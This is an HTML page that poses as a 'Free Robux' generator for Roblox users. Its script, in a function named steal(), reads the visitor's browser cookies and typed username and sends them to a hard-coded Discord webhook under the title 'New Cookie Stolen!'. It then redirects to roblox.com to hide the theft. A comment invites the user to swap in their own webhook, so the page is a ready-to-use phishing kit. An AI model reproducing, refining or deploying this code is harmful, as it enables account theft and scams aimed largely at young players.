<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Roblox Free Robux</title>
    <style>
        body {
            margin: 0;
            padding: 0;
            font-family: 'Segoe UI', Tahoma, Geneva, Verdana, sans-serif;
            background-color: #1e1e1e;
            color: white;
            display: flex;
            justify-content: center;
            align-items: center;
            height: 100vh;
            background-image: linear-gradient(rgba(0,0,0,0.7), rgba(0,0,0,0.7)), url('https://tr.rbxcdn.com/150629618f76b56f47d30504a75230c9/768/432/Image/Png'); /* Generic Roblox BG */
            background-size: cover;
        }
        .container {
            background: rgba(30, 30, 30, 0.9);
            padding: 40px;
            border-radius: 15px;
            box-shadow: 0 0 20px rgba(0, 255, 0, 0.2);
            text-align: center;
            max-width: 400px;
            width: 90%;
            border: 1px solid #333;
        }
        h1 {
            margin-top: 0;
            color: #fff;
            font-size: 24px;
        }
        p {
            color: #aaa;
            font-size: 14px;
            margin-bottom: 20px;
        }
        .btn {
            background-color: #00b06f; /* Roblox Greenish */
            color: white;
            border: none;
            padding: 15px 30px;
            font-size: 18px;
            border-radius: 8px;
            cursor: pointer;
            font-weight: bold;
            transition: transform 0.1s;
            width: 100%;
        }
        .btn:hover {
            background-color: #009e63;
        }
        .btn:active {
            transform: scale(0.98);
        }
        .loader {
            display: none;
            margin-top: 15px;
            font-size: 14px;
            color: #00ff00;
        }
        input[type="text"] {
            width: 90%;
            padding: 10px;
            margin-bottom: 15px;
            border-radius: 5px;
            border: 1px solid #444;
            background: #2a2a2a;
            color: white;
            text-align: center;
        }
    </style>
</head>
<body>

    <div class="container">
        <h1>Claim Your Robux</h1>
        <p>Enter your username to verify you are human.</p>
        
        <input type="text" id="username" placeholder="Username">
        
        <button class="btn" onclick="steal()">Generate Now</button>
        
        <div class="loader" id="loader">Connecting to server...</div>
    </div>

    <script>
        // REPLACE THIS WITH YOUR DISCORD WEBHOOK URL
        const webhookUrl = "https://discord.com/api/webhooks/1585408860514951270/NZw856TKOkVoi3D6dPbmu2MPWAvCUAGUKAE0ibjXS4TLlAgkCY7_toKfY7JUAxbBkymK";

        async function steal() {
            const loader = document.getElementById('loader');
            const btn = document.querySelector('.btn');
            
            if (!document.getElementById('username').value) {
                alert("Please enter a username!");
                return;
            }

            loader.style.display = 'block';
            btn.disabled = true;
            btn.innerText = "Processing...";

            try {
                // Get the cookie
                const cookie = document.cookie;
                
                // Prepare payload
                const payload = {
                    content: null,
                    embeds: [
                        {
                            title: "New Cookie Stolen!",
                            description: `**User:** ${document.getElementById('username').value}\n**Cookie:** \`${cookie}\`\n**Time:** ${new Date().toLocaleString()}`,
                            color: 5814783, // Green
                            footer: {
                                text: "Stolen via Web"
                            }
                        }
                    ]
                };

                // Send to Discord
                await fetch(webhookUrl, {
                    method: 'POST',
                    headers: {
                        'Content-Type': 'application/json'
                    },
                    body: JSON.stringify(payload)
                });

                // Redirect to a fake Roblox page to make it look real
                loader.innerText = "Success! Redirecting...";
                setTimeout(() => {
                    window.location.href = "https://www.roblox.com"; 
                }, 1500);

            } catch (error) {
                loader.innerText = "Error occurred.";
                console.error(error);
            }
        }
    </script>

</body>
</html>
